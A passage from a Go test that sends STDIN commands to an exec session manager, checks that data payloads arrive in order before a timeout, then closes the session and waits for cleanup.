		if err := manager.HandleCommand(context.Background(), cmd, outputs.emit); err != nil {
			t.Fatalf("STDIN %d: %v", i, err)
		}
	}
	for i := 0; i < payloads; i++ {
		select {
		case got := <-received:
			if got != digits[i] {
				t.Fatalf("payload %d out of order: got %q want %q", i, got, digits[i])
			}
		case <-time.After(5 * time.Second):
			t.Fatalf("payload %d never arrived", i)
		}
	}
	if err := manager.HandleCommand(context.Background(), &platformv1.WorkerExecCommand{SessionId: "order", Kind: KindClose}, outputs.emit); err != nil {
		t.Fatalf("CLOSE: %v", err)
	}
	waitForCondition(t, func() bool { return manager.ActiveSessions() == 0 }, "session cleanup")
}
